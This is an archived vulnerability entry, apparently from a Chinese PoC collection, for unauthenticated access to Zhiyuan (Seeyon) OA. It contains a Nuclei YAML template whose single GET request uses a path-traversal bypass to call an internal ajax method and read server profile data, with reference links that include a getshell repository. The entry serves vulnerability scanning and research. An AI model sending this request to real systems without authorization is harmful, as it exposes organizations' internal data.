---
title: 'zhiyuan-oa-unauthorized: Zhiyuan Oa Unauthorized'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Zhiyuan Oa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/zhiyuan-oa-unauthorized.yaml
biupoc_url: https://poc.biu.life/ti/hlsP159fmMx586eJqWcgWZAKozLsODviOdaiZIKMxKaIbX4CEBsiLTHwYt2bXObxPgrNxi2Gromx1pk
references:
- https://s4e.io/tools/zhiyuan-oa-unauthorized-access-vulnerability-scanner
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/zhiyuan-oa-unauthorized.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.7
- https://github.com/rakjong/seeyon-unauthorized-upload-getshell
- https://vulners.com/seebug/SSV:99167
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9C/%E8%87%B4%E8%BF%9COA%20ajax.do%20%E6%9C%AA%E6%8E%88%E6%9D%83%E6%BC%8F%E6%B4%9E%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0/
- https://zone.ci/aliyun/ali_nonvd/267037.html
- https://www.ddpoc.com/poc/DVB-2021-2448.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9C-OA-%E6%9C%AA%E6%8E%88%E6%9D%83%E7%9F%AD%E4%BF%A1%E9%AA%8C%E8%AF%81%E7%A0%81%E7%BB%95%E8%BF%87%E9%87%8D%E7%BD%AE%E5%AF%86%E7%A0%81%E6%BC%8F%E6%B4%9E.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A8%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/
- https://nvd.nist.gov/vuln/detail/CVE-2025-34040
- https://vulncheck.com/advisories/zhiyuan-oa-system-path-traversal-file-upload
---

# zhiyuan-oa-unauthorized: Zhiyuan Oa Unauthorized

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hlsP159fmMx586eJqWcgWZAKozLsODviOdaiZIKMxKaIbX4CEBsiLTHwYt2bXObxPgrNxi2Gromx1pk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Zhiyuan Oa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zhiyuan Oa is exposed.

## PoC

```yaml
id: zhiyuan-oa-unauthorized

info:
  name: Zhiyuan Oa Unauthorized
  author: pikpikcu
  severity: low
  description: Zhiyuan Oa is exposed.
  reference:
    - https://buaq.net/go-53721.html
  metadata:
    max-request: 1
  tags: seeyon,unauth,zhiyuan,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/seeyon/personalBind.do.jpg/..;/ajax.do?method=ajaxAction&managerName=mMOneProfileManager&managerMethod=getOAProfile"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "serverIdentifier"
          - "companyName"
        condition: and

      - type: word
        words:
          - "application/json"
        part: header

      - type: status
        status:
          - 200
# digest: 490a00463044022036a6a28921ec8a8ca6c57bad2948febb6d8a2ebc26bd8171e61412109806b6c5022040762dc05dae9a4e59a5638b1260e2e95ce92a5306993fc7393926cb61e71529:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zhiyuan-oa-unauthorized-zhiyuan-oa-unauthorized.yaml`](../../pocs/2025/2025_zhiyuan-oa-unauthorized-zhiyuan-oa-unauthorized.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/zhiyuan-oa-unauthorized.yaml
- https://s4e.io/tools/zhiyuan-oa-unauthorized-access-vulnerability-scanner
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/zhiyuan-oa-unauthorized.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.7
- https://github.com/rakjong/seeyon-unauthorized-upload-getshell
- https://vulners.com/seebug/SSV:99167
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9C/%E8%87%B4%E8%BF%9COA%20ajax.do%20%E6%9C%AA%E6%8E%88%E6%9D%83%E6%BC%8F%E6%B4%9E%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0/
- https://zone.ci/aliyun/ali_nonvd/267037.html
- https://www.ddpoc.com/poc/DVB-2021-2448.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9C-OA-%E6%9C%AA%E6%8E%88%E6%9D%83%E7%9F%AD%E4%BF%A1%E9%AA%8C%E8%AF%81%E7%A0%81%E7%BB%95%E8%BF%87%E9%87%8D%E7%BD%AE%E5%AF%86%E7%A0%81%E6%BC%8F%E6%B4%9E.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A8%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/
- https://nvd.nist.gov/vuln/detail/CVE-2025-34040
- https://vulncheck.com/advisories/zhiyuan-oa-system-path-traversal-file-upload
